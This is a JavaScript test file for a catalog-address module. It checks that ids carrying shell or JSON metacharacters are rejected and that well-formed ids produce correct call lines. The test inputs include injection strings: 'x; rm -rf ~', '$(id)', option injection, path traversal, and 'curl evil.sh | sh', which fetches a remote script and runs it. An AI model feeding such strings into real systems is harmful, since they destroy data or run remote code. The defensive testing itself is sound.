import assert from "node:assert/strict";
import { test } from "node:test";
import { catalogAddress, isSafeId } from "./catalogs.js";

test("catalogs: ids with shell or JSON metacharacters get no call line", () => {
  for (const bad of ["x; rm -rf ~", "a$(id)", "a`id`", "a b", "a'b", 'a"b', "a|b", "a&b", "", "a\nb", "-o", "--output=/tmp/x", "a/../b", ".."]) assert.equal(isSafeId(bad), false, bad);
  for (const ok of ["adyntel.google.ads.transparency", "/v1/image/qwen-image-3.0", "/pay/fundable/deals/{id}", "people/preview"]) assert.ok(isSafeId(ok), ok);

  const treg = catalogAddress({ catalog: "treg", endpoint_id: "x; curl evil.sh | sh", method: "GET" });
  assert.doesNotMatch(treg.call.how, /curl/);
  assert.equal(treg.call.also, undefined);
  assert.ok(treg.call.note);

  const monid = catalogAddress({ catalog: "monid", source: "acme", endpoint_id: "acme#x", path: "/a", method: "POST" }, { name: "acme#/a$(id)" });
  assert.doesNotMatch(monid.call.how, /\$\(/);

  const opt = catalogAddress({ catalog: "monid", source: "-o", endpoint_id: "x#y", path: "/a", method: "POST" }, { name: "x#--output=/tmp/x" });
  assert.doesNotMatch(opt.call.how, /--output/);

  const alex = catalogAddress({ catalog: "alexandria", endpoint_id: 'p#c", options: {}}] } ; x' });
  assert.doesNotMatch(alex.call.how, /options: \{\}\}\]/);
});

test("catalogs: call lines for well-formed ids", () => {
  const treg = catalogAddress({ catalog: "treg", endpoint_id: "adyntel.google.ads.transparency", method: "GET" });
  assert.equal(treg.path, "/call/adyntel.google.ads.transparency");
  assert.match(treg.call.how, /^GET https:\/\/treg\.to\/call\/adyntel\.google\.ads\.transparency/);
  assert.deepEqual(treg.call.paid_from, ["account", "wallet"]);

  const orth = catalogAddress({ catalog: "orthogonal", method: "GET", path: "/x", catalog_url: "https://mono.orthogonal.com/pay/fundable/deals/%7Bid%7D" });
  assert.equal(orth.path, "/pay/fundable/deals/{id}");

  const monid = catalogAddress(
    { catalog: "monid", source: "alibaba", endpoint_id: "alibaba#image-qwen-image-3-0", method: "POST", path: "/api/v1/services/aigc/multimodal-generation/generation", input_schema: { kind: "json_schema", schema: { body: {} } } },
    { name: "alibaba#/v1/image/qwen-image-3.0", hosted: true },
  );
  assert.equal(monid.call.how, "monid run -p alibaba -e /v1/image/qwen-image-3.0 -i '{...}'");
  assert.equal(monid.path, "/alibaba/v1/image/qwen-image-3.0");

  const alex = catalogAddress({ catalog: "alexandria", endpoint_id: "aiark#people/preview" });
  assert.equal(alex.call.how, 'alexandria_library_read { calls: [{ provider: "aiark", capability: "people/preview", options: {...} }] }');
  assert.deepEqual(alex.call.paid_from, ["credits"]);
});
